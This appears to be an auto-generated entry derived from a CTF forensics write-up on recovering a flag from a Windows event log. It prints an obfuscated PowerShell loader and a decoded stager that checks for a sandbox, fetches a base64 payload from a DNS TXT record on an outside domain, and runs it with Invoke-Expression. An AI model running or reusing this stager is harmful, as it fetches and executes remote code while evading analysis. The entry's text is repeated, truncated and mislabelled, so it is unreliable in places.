# Texas Chainsaw Massacre: Tokyo Drift (forensics, 323 solves, 50 points)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3FC40CC5ACE02ECE`
> Repository: JoanneBiltz/CTF-Writeups
> Original path: temp/forensics_texas_chainsaw_massacre_tokyo_drift/README.md
> Source: https://github.com/JoanneBiltz/CTF-Writeups/blob/e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c/temp/forensics_texas_chainsaw_massacre_tokyo_drift/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Use Gigasheet to open and view the EVTX file. There was too much info to sift through so I downloaded the info to a .csv file. Looking through all of the entries I found the install of the game and found a long hex string. The string converts to : I spent a ton of time manually de-obfuscating the code and ended up with gibberish each time. I ran across PowerDecode and downloaded to try this in another way. Using PowerDecode we get: Run Resolve-DnsName eventlog.zip -Type txt in powershell to get a base64 string. It turns out John Hammond owns the domain eventlog.zip and it's actually a real web domain. I was stuck on this part for a long time because I assumed eventlog.zip was a file so I did

## Concept

Use Gigasheet to open and view the EVTX file. There was too much info to sift through so I downloaded the info to a .csv file. Looking through all of the entries I found the install of the game and found a long hex string. The string converts to : I spent a ton of time manually de-obfuscating the code and ended up with gibberish each time. I ran across PowerDecode and downloaded to try this in another way. Using PowerDecode we get: Run Resolve-DnsName eventlog.zip -Type txt in powershell to get a base64 string. It turns out John Hammond owns the domain eventlog.zip and it's actually a real web domain. I was stuck on this part for a long time because I assumed eventlog.zip was a file so I did

## Objective

Reproduce the documented solution for Texas Chainsaw Massacre: Tokyo Drift (forensics, 323 solves, 50 points) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)

## Tools

strings, file, john

## Phases

### exploitation: Solution

Use Gigasheet to open and view the EVTX file. There was too much info to sift through so I downloaded the info to a .csv file. Looking through all of the entries I found the install of the game and found a long hex string. The string converts to : I spent a ton of time manually de-obfuscating the code and ended up with gibberish each time. I ran across PowerDecode and downloaded to try this in another way. Using PowerDecode we get: Run Resolve-DnsName eventlog.zip -Type txt in powershell to get

Documented artifact:
(('. ( ZT6ENv:CoMSpEc[4,24,'+'25]-joinhx6hx6)( a6T ZT6( Set-variaBle hx6OfShx6 hx6hx6)a6T+ ( [StriNg'+'] [rEGeX]::mAtcheS( a6T ))421]RAhC[,hx6fKIhx6eCALPeR-  93]RAhC[,)89]RAhC[+84]RAhC[+98]RAhC[( EcalPeRC-  63]RAhC[,hx6kwlhx6EcalPeRC-  )hx6)bhx6+hx60Yb0Yhx6+hx6niOj-]52,hx6+hx642,hx6+'+'hx64[cehx6+hx6phx6+hx6SMoC:Vnhx6+hx6ekwl ( hx6+hx6. fKI ) (DnEOTDAhx6+hx6ehx6+hx6r.)} ) hx6+'+'hx6iicsA:hx6+hx6:]GnidOcNhx6+hx6e.hx6+hx6Thx6+hx6xethx6+hx6.hx6+hx6METsys[hx6+hx6 ,_kwhx6+h'+'x6l (REDhx6+hx6AeRmaertS.o'+'Ihx6+hx6 thx6+hx6Chx6'+'+hx6ejbO-Wh'+'x6+hx6En { HCaERoFhx6+hx6fKI) sSERpM'+'oCehx6+hx'+'6dhx6+hx6::hx6+hx6]'+'edOMhx6+hx6'+'nOisSErPMochx6+hx6.NoISSerhx6+hx6pMOc.oi[, ) b'+'0Yhx6+hx6==wDyD4p+S'+'s/l/hx6+hx6i+5GtatJKyfNjOhx6+'+'hx63hx6+hx63hx6+hx64Vhx6+hx6vj6wRyRXe1xy1pB0hx6+hx6AXVLMgOwYhx6+hx6//hx6+hx6Womhx6+hx6z'+'zUhx6+hx6tBhx6+hx6sx/ie0rVZ7hx6+hx6xcLiowWMGEVjk7JMfxVmuszhx6+hx6OT3XkKu9TvOsrhx6+hx6bbhx6+hx6cbhx6+hx6GyZ6c/gYhx6+hx6Npilhx6+hx6BK7x5hx6+hx6Plchx6+hx68qUy

### exploitation: Solution (command 2)

Use Gigasheet to open and view the EVTX file. There was too much info to sift through so I downloaded the info to a .csv file. Looking through all of the entries I found the install of the game and found a long hex string. The string converts to : I spent a ton of time manually de-obfuscating the code and ended up with gibberish each time. I ran across PowerDecode and downloaded to try this in another way. Using PowerDecode we get: Run Resolve-DnsName eventlog.zip -Type txt in powershell to get

Documented artifact:
try {$TGM8A = Get-WmiObject MSAcpi_ThermalZoneTemperature -Namespace "root/wmi" -ErrorAction 'silentlycontinue' ; if ($error.Count -eq 0) { $5GMLW = (Resolve-DnsName eventlog.zip -Type txt | ForEach-Object { $_.Strings }); if ($5GMLW -match '^[-A-Za-z0-9+/]*={0,3}$') { [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($5GMLW)) | Invoke-Expression } } } catch { }

## Source

- Repository: `JoanneBiltz/CTF-Writeups`
- Path: `temp/forensics_texas_chainsaw_massacre_tokyo_drift/README.md`
- Commit: `e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c`
- URL: https://github.com/JoanneBiltz/CTF-Writeups/blob/e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c/temp/forensics_texas_chainsaw_massacre_tokyo_drift/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
